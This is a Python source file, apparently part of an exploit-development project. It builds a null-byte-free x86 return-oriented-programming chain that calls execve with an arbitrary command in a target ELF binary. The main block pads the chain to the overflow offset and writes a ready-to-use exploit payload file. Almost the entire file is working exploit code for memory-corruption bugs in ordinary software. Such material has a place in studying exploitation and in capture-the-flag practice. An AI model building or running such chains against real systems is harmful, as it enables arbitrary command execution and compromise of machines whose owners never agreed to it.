"""
M2: build_execve_chain(binary, command, data_addr)

Builds a no-null-byte ROP chain calling execve(argv[0], argv, NULL)
for an arbitrary, runtime-supplied command line, writing the strings
and pointer array into an arbitrary, runtime-supplied .data address.

Technique studied from ROPgadget's own --ropchain implementation
(ropgadget/ropchain/arch/ropmakerx86.py, Salwan 2014): never push a
literal null dword onto the stack. Any all-zero word needed in memory
is produced at runtime with xor reg,reg and written out, never popped
as a literal.

Where several of the registers we need to set (ebx, ecx, edx) are
always popped together by the same gadget on a given binary, we set
them all in one call to that gadget, rather than with separate pop
gadgets that risk clobbering each other's side effects. If no such
combined gadget exists, we fall back to separate gadgets chosen to
avoid disturbing a register already set earlier in the sequence.

envp is set by pointing edx at a null dword already written in memory
(the argv array's own NULL terminator) rather than needing a dedicated
"xor edx,edx" gadget: a pointer to an empty, NULL-terminated envp array
is just as valid as passing NULL itself.
"""
import struct
from pwn import ELF
from gadgets import find_gadgets

JUNK = 0x41414141


class ChainError(Exception):
    pass


def _has_null_byte(n):
    return b'\x00' in struct.pack('<I', n & 0xffffffff)


def _pick(gadget_list, **filters):
    for g in gadget_list:
        if all(g.get(k) == v for k, v in filters.items()):
            return g
    return None


def _find_pop_seq(popn, reg, avoid=frozenset()):
    best = None
    for g in popn:
        if reg not in g['regs']:
            continue
        if any(r in avoid for r in g['regs'] if r != reg):
            continue
        if best is None or len(g['regs']) < len(best['regs']):
            best = g
    return best


def _find_pop_seq_for_all(popn, regs_needed):
    needed = set(regs_needed)
    best = None
    for g in popn:
        if needed.issubset(set(g['regs'])):
            if best is None or len(g['regs']) < len(best['regs']):
                best = g
    return best


def _emit_pop_seq_multi(parts, popn_entry, value_map):
    parts.append(struct.pack('<I', popn_entry['addr']))
    for reg in popn_entry['regs']:
        if reg in value_map:
            v = value_map[reg]
            if _has_null_byte(v):
                raise ChainError(f"value 0x{v:08x} being popped contains a null byte")
            parts.append(struct.pack('<I', v))
        else:
            parts.append(struct.pack('<I', JUNK))


def _emit_pop_seq(parts, popn_entry, target_reg, value):
    _emit_pop_seq_multi(parts, popn_entry, {target_reg: value})


def _pick_write_gadget(gadgets):
    for w in gadgets['write']:
        pop_dst = _find_pop_seq(gadgets['popn'], w['dst'])
        pop_src = _find_pop_seq(gadgets['popn'], w['src'], avoid={w['dst']})
        xor_src = _pick(gadgets['xor_self'], reg=w['src'])
        if pop_dst and pop_src and xor_src:
            return w, pop_dst, pop_src, xor_src
    raise ChainError("no usable write-what-where gadget found")


def build_execve_chain(binary_path, command, data_addr):
    if isinstance(command, str):
        command = command.encode()
    argv_tokens = command.split(b' ')
    if any(len(t) == 0 for t in argv_tokens):
        raise ChainError("command must not have repeated/leading/trailing spaces")

    elf = ELF(binary_path, checksec=False)
    gadgets = find_gadgets(elf)

    write, pop_dst, pop_src, xor_src = _pick_write_gadget(gadgets)
    xor_eax = _pick(gadgets['xor_self'], reg='eax')
    inc_eax = gadgets['inc_eax'][0] if gadgets['inc_eax'] else None
    int80 = gadgets['int80'][0] if gadgets['int80'] else None

    combo = _find_pop_seq_for_all(gadgets['popn'], {'ebx', 'ecx', 'edx'})
    pop_ebx = pop_ecx = pop_edx_final = None
    if not combo:
        pop_ebx = _find_pop_seq(gadgets['popn'], 'ebx')
        pop_ecx = _find_pop_seq(gadgets['popn'], 'ecx', avoid={'ebx'})
        pop_edx_final = _find_pop_seq(gadgets['popn'], 'edx', avoid={'ebx', 'ecx'})

    missing = [name for name, g in [
        ('xor eax,eax', xor_eax),
        ('inc eax', inc_eax), ('int 0x80', int80),
    ] if not g]
    if not combo and not (pop_ebx and pop_ecx and pop_edx_final):
        missing.append('a way to set ebx, ecx and edx without clobbering each other')
    if missing:
        raise ChainError(f"missing required gadget(s): {', '.join(missing)}")

    parts = []

    def emit_write(dest_addr, value_bytes=None, zero=False):
        if _has_null_byte(dest_addr):
            raise ChainError(f"destination address 0x{dest_addr:08x} contains a null byte")
        _emit_pop_seq(parts, pop_dst, write['dst'], dest_addr)
        if zero:
            parts.append(struct.pack('<I', xor_src['addr']))
        else:
            value = struct.unpack('<I', value_bytes)[0]
            if _has_null_byte(value):
                raise ChainError(f"value 0x{value:08x} being written contains a null byte")
            _emit_pop_seq(parts, pop_src, write['src'], value)
        parts.append(struct.pack('<I', write['addr']))

    addr = data_addr
    token_addrs = []
    for tok in argv_tokens:
        token_addrs.append(addr)
        i = 0
        while i < len(tok):
            chunk = tok[i:i + 4]
            if len(chunk) < 4:
                chunk = chunk + b'A' * (4 - len(chunk))
            emit_write(addr, chunk)
            addr += 4
            i += 4
        term_addr = token_addrs[-1] + len(tok)
        emit_write(term_addr, zero=True)
        addr = term_addr + 4

    argv_array_addr = addr
    for ta in token_addrs:
        emit_write(addr, struct.pack('<I', ta))
        addr += 4
    envp_zero_addr = addr          # this dword holds 0 -- reuse it as envp
    emit_write(addr, zero=True)
    addr += 4

    if combo:
        _emit_pop_seq_multi(parts, combo, {
            'ebx': token_addrs[0],
            'ecx': argv_array_addr,
            'edx': envp_zero_addr,
        })
    else:
        _emit_pop_seq(parts, pop_ebx, 'ebx', token_addrs[0])
        _emit_pop_seq(parts, pop_ecx, 'ecx', argv_array_addr)
        _emit_pop_seq(parts, pop_edx_final, 'edx', envp_zero_addr)

    parts.append(struct.pack('<I', xor_eax['addr']))             # eax = 0
    for _ in range(11):                                          # eax = 11 (execve)
        parts.append(struct.pack('<I', inc_eax['addr']))
    parts.append(struct.pack('<I', int80))                       # syscall

    return b''.join(parts)


if __name__ == '__main__':
    import sys
    from offset_finder import find_offset

    binary, command, data_addr_hex = sys.argv[1], sys.argv[2], sys.argv[3]
    data_addr = int(data_addr_hex, 16)

    offset = find_offset(binary)
    chain = build_execve_chain(binary, command, data_addr)
    payload = b'A' * offset + chain

    with open('exploit_payload', 'wb') as f:
        f.write(payload)

    print(f"offset={offset}, chain={len(chain)} bytes, written to ./exploit_payload")
